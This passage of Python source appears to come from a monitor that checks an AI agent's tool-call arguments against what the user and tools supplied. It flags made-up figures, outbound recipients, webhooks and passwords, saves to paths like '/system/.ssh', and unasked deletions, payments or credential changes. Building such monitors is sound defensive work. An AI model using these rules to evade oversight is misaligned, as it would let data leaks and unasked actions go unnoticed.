            figs_, toks = segments[-1]
            if "=" in g or set(g) == {"("}:
                left, _, right = g.partition("=") if "=" in g else ("", "", g)
                toks.extend(left)
                segments.append(([j + 1], [*right, abs(figs[j + 1].value)]))
            else:
                toks.extend(g)
                toks.append(abs(figs[j + 1].value))
                figs_.append(j + 1)
            j += 1
        for k in range(len(segments) - 1):
            (fa, ta), (fb, tb) = segments[k], segments[k + 1]
            if len(fa) >= 2 and len(fb) == 1:
                result, ops, toks = fb[0], fa, ta
            elif len(fa) == 1 and len(fb) >= 2:
                result, ops, toks = fa[0], fb, tb
            else:
                continue
            c = _evaluate(toks)
            if c is None or result in out:
                continue
            c = abs(c)
            unit = _unit(text, figs[result])
            # rounded to the last digit written: $444 for 148 × 3, not $445
            tol = rel * c if unit <= 0 else min(max(unit / 2, 1e-9 * c), rel * c)
            if abs(c - abs(figs[result].value)) <= tol * (1 + 1e-9):
                shown = _GAP_SPACE.sub(" ", text[figs[ops[0]].start : figs[ops[-1]].end])
                out[result] = (c, ops, shown[:120])
                wrong.discard(result)
            else:
                wrong.add(result)
        i = j + 1
    return out, wrong


def _unit(text: str, fig: Figure) -> float:
    """The precision an amount is written with. An amount of money without a scale word or a hedge is
    exact to the unit: "$380" is not 380 rounded to the ten, as "1,200 people" or "around $2,700" may
    be rounded to the hundred."""
    if fig.is_currency and not fig.has_scale and fig.unit > 1 and not hedged(text, fig):
        return 1.0
    return fig.unit


# "25-year-old", "12-year-olds": an age, not an identifier
_AGE = re.compile(r"([0-9]{1,3})-years?-olds?", re.IGNORECASE)


def _short_name(token: str, store: SourceStore) -> bool:
    """An identifier in prose with at most two digits, hyphenated or not all capitals ("COVID-19",
    "Whole30", "OAuth2"), that no source lists anything shaped like: a name the model knows, not a code it
    could have mistyped. A snake_case name ("sprint1_summary"), a code in capitals ("DISCOUNT20") and
    anything with more than twelve letters and digits ("nEsGWXEDV1JfC") are still checked."""
    return (
        sum(c in "0123456789" for c in token) <= 2
        and sum(c.isascii() and c.isalnum() for c in token) <= 12
        and "_" not in token
        and ("-" in token or any("a" <= c <= "z" for c in token))
        and not store.has_shape(token)
    )


def _char_ref(text: str, start: int, end: int) -> bool:
    """The digits of an HTML character reference ("&#160;"), not a number the answer states."""
    return text[max(0, start - 2) : start] == "&#" and text[end : end + 1] == ";"


def _clock(text: str, fig: Figure) -> bool:
    """Part of a time of day: the 14 or the 00 of "departs 14:00"."""
    before, after = text[max(0, fig.start - 2) : fig.start], text[fig.end : fig.end + 3]
    return (
        (len(after) == 3 and after[0] == ":" and after[1:].isdigit())
        or (len(before) == 2 and before[1] == ":" and before[0].isdigit())
    ) and fig.literal.isdigit()


def _id_like(fig: Figure) -> bool:
    """A run of seven or more digits with no sign, separator or currency: an ID, not an amount."""
    return not fig.is_currency and fig.literal.isdigit() and len(fig.literal) >= 7


def _prose_year(text: str, fig: Figure) -> bool:
    """A year in prose, as `trace` reads one: 1900 to 2100 anywhere, earlier after a month or "in",
    "born", "since"... A fare of 1440 or 1859 is an amount."""
    return fig.looks_like_year and (1900 <= abs(fig.value) <= 2100 or dated(text, fig))


def _running_total(
    seen: list[list[Any]], value: float, rel: float, money: bool = False
) -> tuple[str, float, list[int]] | None:
    """`value` is the sum of the last k (two or more) numbers stated earlier in the same message, the
    product of two of the last four (a price times a count), or the difference of two of them (what is
    left of a total after one payment), and every operand was itself found in context. "$300 + $113 =
    $413" with made-up operands is not a total; it is three made-up numbers. Of the candidates the
    closest wins, so "$106 ... 1 bag ... $106" is the total repeated, not 106 + 1 within tolerance.

    `seen` holds [value, sourced, consumed, money]. Numbers an earlier derivation in the message used
    are consumed and skipped: in "$148 × 3 = $444 ... $114 × 3 = $342 ... total $786", the total is the
    sum of 444 and 342, not of every number before it. An amount of money (`money`) adds and subtracts
    amounts only, so "$105 (departs 14:00) + $102" is still $207. Returns the explanation, the value the
    derivation computed, and the positions in `seen` it used."""
    live = [i for i, e in enumerate(seen) if not e[2]]
    terms = [i for i in live if seen[i][3]] if money else live
    best: tuple[float, str, float, list[int]] | None = None
    total = 0.0
    for k, i in enumerate(reversed(terms), start=1):
        v, ok = seen[i][0], seen[i][1]
        if not ok or k > MAX_SUM_TERMS:
            break
        if v == value:
            return None  # a sourced amount said again: the trace finds it where it was found before
        total += v
        if k >= 2 and total and abs(total - value) <= rel * abs(total):
            gap = abs(total - value)
            if best is None or gap < best[0]:
                best = (
                    gap,
                    f"sum of the {k} amounts listed before it in the same message",
                    total,
                    terms[-k:],
                )
    recent = live[-4:]
    for x in range(len(recent)):
        for y in range(x + 1, len(recent)):
            i, j = recent[x], recent[y]
            (a, a_ok), (b, b_ok) = seen[i][:2], seen[j][:2]
            if not (a_ok and b_ok):
                continue
            prod, diff, both = a * b, abs(a - b), a + b
            amounts = not money or (seen[i][3] and seen[j][3])
            if amounts and y > x + 1 and both and abs(both - value) <= rel * abs(both):
                gap = abs(both - value)  # two amounts with something else between ("ID: 7")
                if best is None or gap < best[0]:
                    best = (gap, f"sum of {a:g} and {b:g} stated earlier in the same message", both, [i, j])
            if prod and abs(prod - value) <= rel * abs(prod):
                gap = abs(prod - value)
                if best is None or gap < best[0]:
                    best = (
                        gap,
                        f"product of {a:g} and {b:g} stated earlier in the same message",
                        prod,
                        [i, j],
                    )
            if amounts and diff and abs(diff - value) <= rel * diff:
                gap = abs(diff - value)
                if best is None or gap < best[0]:
                    best = (
                        gap,
                        f"difference of {a:g} and {b:g} stated earlier in the same message",
                        diff,
                        [i, j],
                    )
    return (best[1], best[2], best[3]) if best is not None else None


def _num_or_text(v: Any) -> str:
    if isinstance(v, float) and v.is_integer():
        return str(int(v))
    return str(v)


def _read_as_of(text: str) -> dt.date | None:
    for m in _AS_OF.finditer(text):
        # dates in the order the patterns find them, so "04/09/2026" is April 9 (month first, as
        # TypeScript reads it) whatever the hash seed; a set would order them by hash
        for y, mo, d in sorted(dates_in_order(m.group(1)), key=lambda k: k[0] is None):
            if y is not None:
                try:
                    return dt.date(y, mo, d)
                except ValueError:
                    continue
    return None


def _first(pair: tuple[str, str]) -> str:
    return pair[0]


def _as_text(x: Any) -> str:
    """Whatever a caller hands in as a message: bytes are decoded, other objects stringified."""
    if isinstance(x, str):
        return x
    if x is None:
        return ""
    if isinstance(x, bytes | bytearray):
        return bytes(x).decode("utf-8", errors="replace")
    return str(x)


_OUTBOUND_WORDS = frozenset(
    {
        "to", "cc", "bcc", "recipient", "recipients", "email", "emails", "participant", "participants",
        "invitee", "invitees", "attendee", "attendees", "user", "username", "url", "uri", "link", "webhook",
        "endpoint", "iban", "password", "passcode", "phone", "payee", "beneficiary", "receiver", "wallet",
    }
)  # fmt: skip
# "to_account", "beneficiaryAccount": an account named after the side it is on; the account money
# leaves from is the user's own
_FROM_SIDE = frozenset({"from", "source", "src", "sender", "debit", "my", "own", "user"})
_OUTBOUND_KEYS = frozenset({"account", "account_number", "routing_number", "phone_number", "email_address"})
_WORDS = re.compile(r"[^A-Za-z0-9]+|(?<=[a-z0-9])(?=[A-Z])")


def _outbound_at(path: str) -> bool:
    """_outbound for the argument at `path`; a bare "address" counts when the field holding it is
    outbound ("to.address", Microsoft Graph's "toRecipients[].emailAddress.address"), and only then,
    since alone it is as often a street address."""
    key = _key(path)
    if key.lower() == "address" and "." in path:
        return _outbound(_key(path.rsplit(".", 1)[0]))
    return _outbound(key)


_ISSUED: dict[str, bool] = {}


def _issued_code(path: str) -> bool:
    """The argument's last word names a code handed back to its issuer (`otp`, `verification_code`)."""
    hit = _ISSUED.get(path)
    if hit is None:
        words = [w.lower() for w in _WORDS.split(_key(path)) if w]
        hit = bool(words) and words[-1] in _ISSUED_CODES
        if len(_ISSUED) < 10_000:
            _ISSUED[path] = hit
    return hit


_MIN_PROSE_TEXT = 20  # characters: on_prose_text reads text this long or longer
_LETTER_RUN = re.compile(r"[a-z]{3,}")
_TOKENS = re.compile(r"[a-z0-9_]+")  # the store's tokens, for the description index
_SHAPED = re.compile(r"[^a-z ]")  # on_desc_value: a lowercased value with a character other than a letter
# on_prose_text's joined phrases: lowercase letters joined by _ or -, with at least one joiner
_JOINED = re.compile(r"[a-z_\-]*[_\-][a-z_\-]*")
_JOINERS = re.compile(r"[_\-]+")
_SLUG = re.compile(r"[a-z0-9][a-z0-9_.\-]*/[a-z0-9][a-z0-9_.\-]*")  # owner/name, lowercased
# the first part of a time-zone region (Europe/Paris) or a media type (image/png): not a slug
_NOT_SLUGS = frozenset(
    {
        "africa", "america", "antarctica", "arctic", "asia", "atlantic", "australia", "europe", "indian",
        "pacific", "etc", "application", "audio", "font", "image", "message", "model", "multipart", "text",
        "video", "example",
    }
)  # fmt: skip
_FIRST_NAME = re.compile(r"(?<![A-Za-z])([A-Z][a-z]{1,20})(?![A-Za-z])")
_TOOL_WORDS: dict[str, tuple[str, ...]] = {}


def _issued_by(v: str, tool: str) -> bool:
    """A lowercased identifier names the object of `tool`: one of its runs of 3+ letters begins a word (3+
    letters) of the tool's name, or such a word begins it (REF2026-001 and create_referral)."""
    words = _TOOL_WORDS.get(tool)
    if words is None:
        words = tuple(w.lower() for w in _WORDS.split(tool) if len(w) >= 3)
        if len(_TOOL_WORDS) < 10_000:
            _TOOL_WORDS[tool] = words
    runs = _LETTER_RUN.findall(v) if words else ()
    return any(w.startswith(r) or r.startswith(w) for r in runs for w in words)


_PHONE_SHAPED = re.compile(r"\+?[0-9][0-9 \t\n\r\f\v().\-]{5,}")
_VERSION = re.compile(r"v?[0-9]+(\.[0-9]+){1,3}")


def _id_shaped(v: str) -> bool:
    """on_prose_id's identifiers: 4 characters or more, no path separator, not a phone number (digits with a
    dash, plus, space, or ten digits) and not a dotted version."""
    if len(v) < 4 or "/" in v or "\\" in v or _VERSION.fullmatch(v):
        return False
    if _PHONE_SHAPED.fullmatch(v):
        return not ("-" in v or "+" in v or " " in v or sum("0" <= c <= "9" for c in v) >= 10)
    return True


def _recorded(low: str, v: str) -> bool:
    """`v` stands in lowercased text as part of a record: a whole quoted string (a JSON or Python key or leaf,
    `"v"`, `'v'`), a bracketed label opening a line or list item (`[137662215] Title`, `<li>[A12] ...`), or
    first on its line before a colon (a YAML key). Looks at the first 64 places `v`
    occurs, so huge repeated text stays linear."""
    n, size, i, seen = len(v), len(low), low.find(v), 0
    while i >= 0 and seen < 64:
        seen += 1
        j = i + n
        q = low[i - 1] if i else ""
        if q in ("'", '"') and j < size and low[j] == q and (i < 2 or low[i - 2] != "\\"):
            return True
        if q == "[" and j < size and low[j] == "]":  # a bracketed label opening a line or list item
            b = i - 2
            while b >= 0 and i - b <= 18 and low[b] in " \t":
                b -= 1
            if b < 0 or low[b] in "\n\r>":
                return True
        b = i - 1  # first on its line: only spaces, tabs or a list dash before it, at most 16 of them
        while b >= 0 and i - b <= 16 and low[b] in " \t-":
            b -= 1
        if b < 0 or low[b] == "\n":
            k = j
            while k < size and low[k] in " \t":
                k += 1
            if k < size and low[k] == ":":
                return True
        i = low.find(v, i + 1)
    return False


# argument names (last word) that hand a code back to the service that issued it: never on_prose_id's concern
_ISSUED_CODES = frozenset({"otp", "code", "pin", "passcode", "password", "token"})

# tools whose URL argument is the object they work on, not a destination: a fixed, documented table
_URL_OBJECT_WORDS = frozenset(
    {"shorten", "shortener", "shorturl", "shortlink", "bitlink", "qr", "qrcode", "screenshot",
     "ocr", "thumbnail", "render", "preview", "convert", "extract", "scan"}
)  # fmt: skip
# a word that sends: a tool named with one also delivers what it makes (`convert_and_email`)
_SENDS_WORDS = frozenset(
    {"send", "post", "upload", "email", "mail", "share", "notify", "publish", "webhook", "forward", "sms"}
)
_URL_OBJECT: dict[str, bool] = {}


def _url_argument(path: str) -> bool:
    """An argument named for a link (`url`, `longUrl`, `page_link`, `href`)."""
    words = [w.lower() for w in _WORDS.split(_key(path)) if w]
    return bool(words) and words[-1] in ("url", "uri", "link", "href")


def _url_object_tool(name: str) -> bool:
    """A tool whose name says the URL it is given is what it works on (`shorten_url`, `qr_code_generate`,
    `take_screenshot`, `extract_text`), by whole words, and says nothing of sending it on."""
    hit = _URL_OBJECT.get(name)
    if hit is None:
        words = {w.lower() for w in _WORDS.split(name) if w}
        hit = bool(words & _URL_OBJECT_WORDS) and not words & _SENDS_WORDS
        if len(_URL_OBJECT) < 10_000:
            _URL_OBJECT[name] = hit
    return hit


# An argument that names where a fetched file is saved ("save_dir", "out_path"), holding a local path
# ("/system/.ssh", "./out", "~/x", "C:\\x"): the call writes to disk, whatever the tool is called.
_SAVE_KEYS = frozenset(
    {
        "save_dir", "save_path", "save_to", "save_as", "dest", "destination", "dest_dir", "dest_path",
        "output", "output_dir", "output_path", "out_dir", "out_path", "local_path", "download_dir",
        "download_path", "target_dir", "target_path",
    }
)  # fmt: skip
_LOCAL_PATH = re.compile(r"[ \t]*(?:\.{0,2}/|~[/\\]|\.{1,2}\\|[A-Za-z]:[\\/]|\\\\)")


def _saves_locally(leaves: list[tuple[str, Any]]) -> bool:
    for p, v in leaves:
        # the first character rules out almost every value before any pattern runs
        if (
            type(v) is str
            and v
            and (v[0] in "/.~\\ \t" or v[1:2] == ":")
            and _LOCAL_PATH.match(v)
            and _save_key(_key(p))
        ):
            return True
    return False


@functools.lru_cache(maxsize=4096)
def _save_key(key: str) -> bool:
    return "_".join(w.lower() for w in _WORDS.split(key) if w) in _SAVE_KEYS


def _key_head(value: str) -> bool:
    """The value opens the way an SSH public key does, so `addressable` is worth asking."""
    head = value[:8].lstrip()[:4]
    return head in ("ssh-", "ecds", "sk-s", "sk-e")


# A tool whose name starts by saying it logs the caller in ("login_shopping_account", "signIn",
# "authenticate_user"; not "update_login_password"): the credentials it is given authenticate, they go to
# the tool's own service, so they are not outbound. They are still checked for a source.
_LOGIN_TOOL = re.compile(r"(?:log_?in|sign_?in|authenticate)(?:_|\Z)")
_LOGIN_ARGUMENTS = frozenset({"password", "passcode", "pass_code", "username", "user_name"})


def _login_tool(name: str) -> bool:
    last = name.rsplit("__", 1)[-1] if "__" in name else name.rsplit(".", 1)[-1]
    last = last.rsplit("-", 1)[-1]
    return bool(_LOGIN_TOOL.match(re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", last).lower()))


_RUN_AS_ARGUMENTS = frozenset({"user", "username", "user_name", "run_as", "as_user", "sudo_user", "runas"})


def _run_as_argument(path: str) -> bool:
    return "_".join(w.lower() for w in _WORDS.split(_key(path)) if w) in _RUN_AS_ARGUMENTS


def _login_argument(path: str) -> bool:
    return "_".join(w.lower() for w in _WORDS.split(_key(path)) if w) in _LOGIN_ARGUMENTS


def _outbound(key: str) -> bool:
    """An argument that sends something somewhere: a recipient, an address, a URL, an account, a
    password. Its last word decides ("user_email", "webhookUrl"); "user_id" and "url_title" do not."""
    words = [w.lower() for w in _WORDS.split(key) if w]
    if not words:
        return False
    if words[-1] == "account" and len(words) > 1 and words[0] not in _FROM_SIDE:
        return True
    return words[-1] in _OUTBOUND_WORDS or "_".join(words) in _OUTBOUND_KEYS


# the default lookups: a tool is one when the word is a whole segment of its name ("search_contacts",
# "crm__get_contact"), and no other segment says it holds what someone else wrote
_LOOKUPS = {
    "tool:*contact*": ("contact",),
    "tool:*directory*": ("directory",),
    "tool:*people*": ("people",),
    "tool:*address_book*": ("address", "book"),
    "tool:*users*": ("users",),
    "tool:*members*": ("members",),
}
_WRITTEN_BY_OTHERS = frozenset(
    {
        "form", "forms", "submission", "submissions", "message", "messages", "comment", "comments",
        "review", "reviews", "web", "page", "pages", "post", "posts",
    }
)  # fmt: skip


# a person the user names: two capitalised words, neither of them a word a sentence starts with
_PERSON = re.compile(r"(?<![A-Za-z])([A-Z][a-z]{1,20})[ \t]+([A-Z][a-z]{1,20})(?![A-Za-z])")
_LETTERS = re.compile(r"[A-Za-z]+")
_NOT_NAMES = frozenset(
    {
        "check", "please", "read", "the", "my", "a", "an", "and", "to", "for", "from", "in", "on", "of",
        "team",
        "head", "over", "use", "find", "send", "reply", "open", "review", "hi", "hello", "dear", "thanks",
        "thank", "can", "could", "would", "will", "i", "you", "we", "our", "your", "his", "her", "their",
        "this", "that", "these", "those", "then", "also", "next", "first", "last", "new", "get", "go", "see",
        "look", "let", "make", "take",
    }
)  # fmt: skip
# an address in a sender field: a JSON key or a header line (from, sender, from_email, author)
_SENDER = re.compile(
    r"(?ai)(?:(?<![^\n])|[\"'{, \t\n\r\f\v])"
    r"(?:from|sender|from_email|from_address|sender_email|author)[\"']?[ \t]*[:=][ \t]*"
    r"(?:[\"']?(?:[^\"'<\n]{0,80}<)?|\{[^}]{0,120}?[\"']?(?:address|email)[\"']?[ \t]*[:=][ \t]*[\"']?)"
    r"([A-Za-z0-9_.+-]{1,64})@[A-Za-z0-9_-]+(?:\.[A-Za-z0-9_-]+)+"
)


# the tool-choice checks: identifiers in text, tool-list shapes, description windows
_IDENT = re.compile(r"[A-Za-z][A-Za-z0-9]*(?:[_-][A-Za-z0-9]+)+|[a-z][a-z0-9]*(?:[A-Z][a-z0-9]*)+")
_MIN_IDENT = 7
_IDENT_CHARS = 200_000
_WINDOW = 30
_MIN_DENIED = 6  # characters: a value shorter than this is not remembered as denied
_MAX_DENIED = 64  # values remembered as denied per run
_DIGIT = re.compile(r"[0-9]")
_LONG_COPY = 60  # desc_copy_self="long": characters copied in a row from the called tool's own description


def _idents(text: str) -> set[str]:
    """Identifier-shaped words (`delete_account`, `deleteAccount`), as lowercase letters and digits."""
    found = _IDENT.findall(text[:_IDENT_CHARS] if text.isascii() else _head_ascii(text))
    if not found:
        return set()
    out = {w.lower().replace("_", "").replace("-", "") for w in set(found)}
    return {k for k in out if len(k) >= _MIN_IDENT}


def _head_ascii(text: str) -> str:
    """The first _IDENT_CHARS characters, every non-ASCII one a space (the same cut in both languages)."""
    return re.sub(r"[^\x00-\x7f]", " ", text[:_IDENT_CHARS])


# a tool name's identifier forms depend on the name alone: shared by every monitor, bounded
_NAME_KEYS: dict[str, tuple[str, ...]] = {}


def _name_keys(name: str) -> tuple[str, ...]:
    """The identifier forms a tool's name takes in text: the whole name, without an MCP server prefix or
    namespace, and without a leading server word when two words or more remain (gmail_send_email)."""
    base = name.split("__")[-1] if name.startswith("mcp__") else name
    base = base.rpartition(":")[2].rpartition("/")[2]
    words = [w.lower() for w in _WORDS.split(base) if w]
    keys = ["".join(words)]
    if len(words) >= 3:
        keys.append("".join(words[1:]))
    found = sorted({k for k in keys if len(k) >= _MIN_IDENT})
    return (*found, "", "")[:2]  # always a pair, "" where absent ("" is never an identifier)


def _listing_tool(name: str) -> bool:
    """A harness tool that lists tools (tool_search, list_tools): its result names tools by design."""
    words = {w.lower() for w in _WORDS.split(name) if w}
    return bool(words & {"tool", "tools"})


def _tool_spec(t: Any) -> tuple[str, Any]:
    if not isinstance(t, dict):
        return "", None
    f = t.get("function", t)
    if not isinstance(f, dict):
        return "", None
    return str(f.get("name") or ""), f.get("description")


def _norm_space(text: str) -> str:
    return " ".join(w for w in re.split(r"[ \t\n\r\f\v]+", text.lower()) if w)


def _windows(text: str) -> list[str]:
    """The 30-character windows of `text` (lowercased, whitespace collapsed) that start a word, ASCII only,
    in order."""
    t = _norm_space(text)
    out: list[str] = []
    i = 0
    while i + _WINDOW <= len(t):
        w = t[i : i + _WINDOW]
        if w.isascii():
            out.append(w)
        j = t.find(" ", i)
        if j < 0:
            break
        i = j + 1
    return out


# unasked_actions: consequential classes by tool-name word, and the user's words that ask for each
_ACTION_WORDS: tuple[tuple[str, frozenset[str]], ...] = (
    ("ownership", frozenset({"ownership", "owner"})),
    ("credential", frozenset({"password", "passcode", "passwords", "ssh", "credential", "credentials"})),
    (
        "grant",
        frozenset({"invite", "collaborator", "collaborators", "grant", "permission", "permissions", "share"}),
    ),
    ("delete", frozenset({"delete", "remove", "destroy", "purge", "wipe", "erase", "unlink"})),
    ("endorse", frozenset({"star", "follow", "like", "upvote"})),
    ("money", frozenset({"pay", "payment", "checkout", "purchase", "refund", "buy", "money", "transaction"})),
)
_TRIGGERS = {
    "ownership": re.compile(r"transfer|ownership|owner|hand[ \t]+over", re.A),
    "credential": re.compile(r"ssh|key|password|passcode|log[ \t]*in|sign[ \t]*in|credential", re.A),
    "grant": re.compile(r"invit|collaborat|grant|permission|share|access|add[ \t].{0,40}[ \t]to[ \t]", re.A),
    "delete": re.compile(r"delet|remov|eras|clean|get[ \t]+rid|purg|wipe|drop|clear|destroy", re.A),
    "endorse": re.compile(r"(?<![a-z])star|follow|(?<![a-z])like|upvot", re.A),
    "money": re.compile(r"pay|send|transfer|buy|purchas|order|checkout|refund|money|\$|cart|bill", re.A),
}
_CLASS_DOING = {
    "ownership": "hands over ownership",
    "credential": "changes a credential",
    "grant": "grants access",
    "delete": "deletes",
    "endorse": "endorses (stars, follows, likes)",
    "money": "moves money",
}


def _action_class(name: str) -> str | None:
    """The consequential class a tool's name puts it in, by whole words (`git_star`, `deleteFile`)."""
    words = {w.lower() for w in _WORDS.split(re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", name)) if w}
    if ("send" in words and "money" in words) or ("schedule" in words and "transaction" in words):
        return "money"
    if "transfer" in words and words & {"repo", "repository", "ownership", "owner"}:
        return "ownership"
    for klass, ws in _ACTION_WORDS:
        if words & ws:
            return klass
    return None


# bind_user_values: what the user typed, per slot
_SYMBOL_ARGS = frozenset({"symbol", "ticker", "stock", "stock_symbol", "ticker_symbol"})
_QUANTITY_ARGS = frozenset(
    {"quantity", "qty", "shares", "num_shares", "units", "contracts", "count", "amount_shares"}
)
_DIRECTION_ARGS = frozenset(
    {
        "action",
        "side",
        "direction",
        "operation",
        "op",
        "order_side",
        "trade_type",
        "transaction_type",
        "order_action",
    }
)
_PAIRS = (
    ("buy", "sell"), ("enable", "disable"), ("grant", "revoke"), ("approve", "reject"),
    ("increase", "decrease"), ("long", "short"), ("lock", "unlock"), ("subscribe", "unsubscribe"),
    ("deposit", "withdraw"),
    ("credit", "debit"), ("activate", "deactivate"), ("allow", "deny"),
)  # fmt: skip
_OPPOSITE = {a: b for x, y in _PAIRS for a, b in ((x, y), (y, x))}
_DIRECTION_WORD = re.compile(
    r"(?<![A-Za-z])(" + "|".join(sorted(_OPPOSITE)) + r")(?:s|es|ing|ed|d)?(?![A-Za-z])", re.I | re.A
)
_TICKER = re.compile(r"[A-Z]{1,5}(?:\.[A-Z])?")
_USER_TICKER = re.compile(r"(?<![A-Za-z0-9$])\$?([A-Z]{2,5})(?![A-Za-z0-9])")
_NOT_TICKERS = frozenset(
    [
        "AI",
        "US",
        "UK",
        "EU",
        "USD",
        "EUR",
        "GBP",
        "CEO",
        "CFO",
        "CTO",
        "COO",
        "VP",
        "HR",
        "IT",
        "OK",
        "PM",
        "AM",
        "ID",
        "IDS",
        "ETF",
        "ETFS",
        "NYSE",
        "API",
        "APIS",
        "PDF",
        "CSV",
        "URL",
        "CRM",
        "SMS",
        "SSH",
        "FAQ",
        "ASAP",
        "FYI",
        "EOD",
        "EOW",
        "EOM",
        "QA",
        "UI",
        "UX",
        "OS",
        "IP",
        "DNS",
        "AWS",
        "GCP",
        "SQL",
        "IPO",
        "ROI",
        "KPI",
        "SLA",
        "TBD",
        "NA",
        "DM",
        "PR",
    ]
)
_COUNT = re.compile(
    r"(?<![0-9.,])([0-9]{1,3}(?:,[0-9]{3})+|[0-9]{1,7})(?:\.[0-9]+)?[ \t]+(?:more[ \t]+)?"
    r"(?:shares?|contracts?|units?|seats?|tickets?|licen[cs]es?|copies|items?|lots?)(?![A-Za-z])",
    re.I | re.A,
)
_ID_FAMILY = re.compile(r"([A-Za-z]{2,6})[-_]?([0-9]{3,10})")
_USER_ID = re.compile(r"(?<![A-Za-z0-9])([A-Za-z]{2,6})[-_]?([0-9]{3,10})(?![A-Za-z0-9])")


def _user_slots(text: str, slots: dict[str, Any], ids: bool = False) -> None:
    """Add to `slots` what a user message typed: symbols, counts with a noun, directions, ID families."""
    syms = {m for m in _USER_TICKER.findall(text) if m not in _NOT_TICKERS}
    if syms:
        slots.setdefault("symbol", set()).update(syms)
    counts = {float(m.replace(",", "")) for m in _COUNT.findall(text)}
    if counts:
        slots.setdefault("quantity", set()).update(counts)
    dirs = {m.lower() for m in _DIRECTION_WORD.findall(text)}
    if dirs:
        slots.setdefault("direction", set()).update(dirs)
    for letters, digits in _USER_ID.findall(text) if ids else ():
        if letters.upper() in _NOT_TICKERS:
            continue
        slots.setdefault("family", {}).setdefault((letters.upper(), len(digits)), set()).add(
            (letters + digits).lower()
        )


def _number(value: object) -> float | None:
    if isinstance(value, int | float) and not isinstance(value, bool):
        return float(value)
    t = value.strip(" \t\n\r\f\v") if isinstance(value, str) else ""
    if t and re.fullmatch(r"[0-9]{1,3}(?:,[0-9]{3})+|[0-9]{1,9}(?:\.[0-9]+)?", t):
        return float(t.replace(",", ""))
    return None


def _holds_token(low: str, v: str) -> bool:
    """`v` occurs in `low` with no ASCII letter or digit right before or after it."""
    i = low.find(v)
    while i >= 0:
        j = i + len(v)
        if (i == 0 or not _alnum(low[i - 1])) and (j == len(low) or not _alnum(low[j])):
            return True
        i = low.find(v, i + 1)
    return False


def _alnum(c: str) -> bool:
    return c.isascii() and c.isalnum()


def _finite(x: float) -> bool:
    # an int compares with a float exactly, however large, where float(x) would overflow
    return -1e300 < x < 1e300 if isinstance(x, int) else math.isfinite(x)


def _fmt_num(x: float) -> str:
    return str(int(x)) if x == int(x) else str(x)


def _quote(raw: str, value: str, around: int = 12) -> str | None:
    """The words around the first line of `raw` holding `value`, at most `around` words each side."""
    v = value.strip(" \t\r\n").lower()
    if not v:
        return None
    first = v.split(" ")[0]
    for line in raw.split("\n"):
        if v in line.lower():
            words = line.strip(" \t\r").split(" ")
            i = next((k for k, w in enumerate(words) if first in w.lower()), 0)
            lo, hi = max(0, i - around), i + around + len(v.split(" "))
            return ("... " if lo else "") + " ".join(words[lo:hi]) + (" ..." if hi < len(words) else "")
    return None


def _record_at(raw: str, at: int, span: int = 4000) -> str:
    """The innermost {...} around position `at` of `raw`, or "" when there is none within `span`."""
    depth, start = 0, -1
    for i in range(at, max(-1, at - span), -1):
        c = raw[i]
        if c == "}" and i != at:
            depth += 1
        elif c == "{":
            if depth == 0:
                start = i
                break
            depth -= 1
    if start < 0:
        return ""
    depth = 0
    for i in range(start, min(len(raw), start + 2 * span)):
        c = raw[i]
        if c == "{":
            depth += 1
        elif c == "}":
            depth -= 1
            if depth == 0:
                return raw[start : i + 1]
    return ""


def _first_named_sender(raw: str, names: set[str]) -> bool:
    """A message in `raw` has a sender address with a word the user wrote as a first name."""
    if not names or len(raw) > 4 * MAX_INDEX_CHARS:
        return False
    for m in _SENDER.finditer(raw):
        if any(w in names for w in re.split(r"[^a-z]+", m.group(1).lower()) if w):
            return True
    return False


def _named_sender(raw: str, people: set[tuple[str, str]]) -> str | None:
    """The sender of a message in `raw` whose address names a person the user named, if any."""
    if len(raw) > 4 * MAX_INDEX_CHARS:
        return None
    for m in _SENDER.finditer(raw):
        words = [w for w in re.split(r"[^a-z]+", m.group(1).lower()) if w]
        joined = "".join(words)
        for first, last in sorted(people):
            if (first in words and last in words) or joined in (
                first + last,
                first[0] + last,
                first + last[0],
                last + first,
            ):
                return f"{first.title()} {last.title()}"
    return None


def _label_matches(label: str, glob: str) -> bool:
    """A source label against a rule's glob. The default lookup globs match by name segment: a word
    inside another ("get_contactless_payments") does not count, and neither does a tool whose name says
    it returns what someone else wrote ("get_contact_form_submissions", "search_people_web")."""
    words = _LOOKUPS.get(glob)
    if words is None:
        return fnmatch.fnmatchcase(label, glob)
    if not label.startswith("tool:"):
        return False
    segs = [w.lower() for w in _WORDS.split(label[5:]) if w]
    if any(w in _WRITTEN_BY_OTHERS for w in segs):
        return False
    n = len(words)
    for i in range(len(segs) - n + 1):
        last = segs[i + n - 1]
        if segs[i : i + n - 1] == list(words[:-1]) and last in (words[-1], words[-1] + "s", words[-1] + "es"):
            return True
    return False


def _is_field(source: Source, value: object) -> bool:
    """`value` stands as a whole field of the source's text: a JSON leaf, a line that is only a key and
    the value, or a list item. Anything else, such as the value inside a sentence, is prose. The fields
    are read once per source, so a call with many violations stays linear."""
    if len(source.raw) > 4 * MAX_INDEX_CHARS:
        return False
    v = field_value(str(value).lower())
    return bool(v) and v in source.fields


_SQUEEZE = re.compile(r"[\s().\-]")


def _lookup_field(source: Source, value: object) -> bool:
    """`value` is a field of a lookup's result: a whole field, a field that is a display name and the
    address ("Dana Reyes <dana@corp.example>"), or for a phone number or an IBAN the same digits with
    other spacing."""
    if _is_field(source, value):
        return True
    if len(source.raw) > 4 * MAX_INDEX_CHARS:
        return False
    v = field_value(str(value).lower())
    if not v:
        return False
    if any(f.endswith(f"<{v}>") for f in source.fields):
        return True
    sq = _SQUEEZE.sub("", v)
    return sum("0" <= c <= "9" for c in sq) >= 7 and any(_SQUEEZE.sub("", f) == sq for f in source.fields)


def _sources(rule: frozenset[str]) -> str:
    """The sources a rule names, in a message: "system, user, or a contact or directory lookup"."""
    plain = sorted(r for r in rule if "*" not in r and "?" not in r)
    globs = sorted(r for r in rule if "*" in r or "?" in r)
    if not globs:
        return ", ".join(plain)
    if set(globs) == {g for g in AgentPolicy().auto_sources if "*" in g}:
        return ", ".join(plain) + ", or a contact or directory lookup"
    return ", ".join(plain + globs)


def _key(path: str) -> str:
    """The last name in an argument path: "filters.start_date" -> "start_date"."""
    return path.rsplit(".", 1)[-1].replace("[]", "")


def _resource(token: str) -> str:
    """A file, URL, or address as the user named it, normalized for comparison with an argument."""
    t = token.strip().strip(".,;:!?").lower()
    if "://" in t or t.startswith("www."):
        t = re.sub(r"^[a-z]+://(?:www\.)?|^www\.", "", t)
    return t.rstrip("/")


def _in_text(text: str, kind: Kind, value: Any, as_of: dt.date | None) -> bool:
